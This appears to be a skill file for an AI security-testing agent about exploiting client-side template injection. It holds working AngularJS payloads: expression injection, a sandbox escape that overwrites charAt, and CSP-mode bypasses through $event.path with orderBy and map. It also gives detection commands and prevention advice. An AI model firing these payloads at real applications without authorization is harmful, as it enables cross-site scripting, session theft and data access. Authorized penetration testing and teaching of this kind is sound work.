---
name: client-side-template-injection
description: "Exploit client-side template injection and AngularJS sandbox escapes without HTML angle brackets, including CSP-mode bypasses using $event.path, orderBy, and map. Use when an app renders user input in client-side templates or AngularJS expressions."
---

# Client-side template injection (CSTI)

CSTI happens when user input is embedded into a client-side template and the
framework evaluates it as an expression. HTML encoding does not prevent it:
frameworks often HTML-decode content before finding and evaluating expressions.

Related skills: `xss-finding`, `xss-context-payloads`, `csp-bypass`,
`xss-filter-evasion`.

## 1. Detect the framework

Check the DOM and network bundles:

```bash
bctl --session steel eval 'JSON.stringify({angular:!!window.angular, ngApp:!!document.querySelector("[ng-app]"), ngVersion:window.angular?.version?.full, vue:!!window.Vue, react:!!window.React})'
```

Look for:

- AngularJS: `ng-app`, `ng-model`, `ng-bind`, `ng-focus`, `{{...}}`, old
  `angular.js`/`angular.min.js` bundle
- Vue: `v-html`, `{{ }}`, `v-bind`, `data-v-*`
- Knockout, Handlebars, Ember, or custom client templates
- Server-rendered HTML that contains a client-side template expression (even
  `index.html` loaded by a SPA)

## 2. Test for expression evaluation

Inject simple expressions where user input is rendered:

```js
{{7*7}}
{{constructor.constructor('alert(document.domain)')()}}
```

For AngularJS with HTML encoding, angle brackets are unnecessary; the payload
above is plain text. If it evaluates, you have CSTI/XSS.

Also test in attributes and URL parameters; AngularJS scans the whole document
when `ng-app` is present.

## 3. AngularJS sandbox escape

AngularJS versions before 1.6 had a sandbox. Even after its removal, the
framework still evaluates expressions and can bypass CSP restrictions.

### Classic sandbox escape

The sandbox rewrites expressions and checks identifiers. Overwrite `charAt` so
the sandbox's `isIdent()` check always passes:

```js
'a'.constructor.prototype.charAt=[].join
```

Then execute through AngularJS `$eval`:

```js
$eval('x=alert(1)')
```

Full expression:

```js
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}
```

Why: `[].join` makes `charAt()` return a whole string instead of one character;
AngularJS's `isIdent` check compares the whole string against one-char ranges
and gets confused, allowing otherwise blocked identifiers to pass.

### No-string / advanced escape

If quotes are blocked, build strings using `String.fromCharCode` via a string's
constructor, and use the `orderBy` filter to pass an expression if `$eval` is
unavailable:

```js
[123]|orderBy:'Some string'
```

`orderBy` accepts an expression, so it can be used to execute your payload.
A typical structure:

```js
{{$eval('x=alert(1)')}}
```

If `$eval` is undefined, use `orderBy` with a constructor-created function and
`String.fromCharCode` (lab: AngularJS sandbox escape without strings).

### AngularJS CSP mode bypass

In CSP mode AngularJS parses expressions differently and avoids the `Function`
constructor, so the classic sandbox escape fails. AngularJS still defines its
own event directives (e.g. `ng-focus`) and exposes `$event`.

In Chrome (and the Academy lab environment), the `$event`/event object has a
`path` array whose last element is `window`; if `path` is unavailable in the
target browser, test `$event.composedPath()`. Use `orderBy` to enumerate the
array and reach `window` indirectly:

```html
<input autofocus ng-focus="$event.path|orderBy:'[].constructor.from([1],alert)'">
```

`from()` converts an array and calls the function in the second argument on each
element; passing `alert` hides the window reference from the sandbox.

If there is a length restriction, use `map()` to call `alert` for each item
without explicitly accessing `window`:

```js
[1].map(alert)
```

Combined example:

```html
<input autofocus ng-focus="$event.path|orderBy:'[1].map(alert)'">
```

The 2020 PortSwigger Research CSP bypass used a 56-character variant of this
approach. Verify the AngularJS version and whether `ng-csp` is active.

## 4. Other client-side frameworks

- **Vue**: template syntax `{{...}}`; `v-html` is a sink; look for expression
  evaluation and prototype/constructor access if untrusted templates exist.
- **React**: JSX escapes by default; dangerous sinks are
  `dangerouslySetInnerHTML`, `href="javascript:..."`, `src` with user input,
  or server HTML injected into DOM. React's CSP bypass/gadget research uses
  script gadgets rather than classic template expressions.
- **Angular (modern)**: sandbox is gone, but `bypassSecurityTrustHtml`,
  bypassing the sanitizer, and unsafe template construction are relevant.
- **Other**: Handlebars/Knockout/Ember client templates — test expression
  evaluation and constructor access.

## 5. Verification, CSP, and impact

- Use `alert(document.domain)` or `print()` for proof; verify in the browser
  with `bctl`.
- AngularJS expressions may execute even when inline scripts and event handler
  attributes are blocked by CSP, because the framework itself evaluates them.
  If CSP still blocks execution, move to `csp-bypass`.
- CSTI impact is the same as XSS: same-origin JS, data access, CSRF bypass,
  session actions.

## 6. Prevention

- Never concatenate untrusted input into a client-side template.
- Use static templates with data binding/escaping (React/Vue/Angular default
  interpolation).
- Filter/encode template syntax (`{{`, `ng-`, `v-`) if user text must be
  embedded; HTML encoding alone is insufficient because frameworks decode first.
- Keep frameworks patched; avoid legacy AngularJS with sandbox, and do not rely
  on client-side sandboxes as a security boundary.
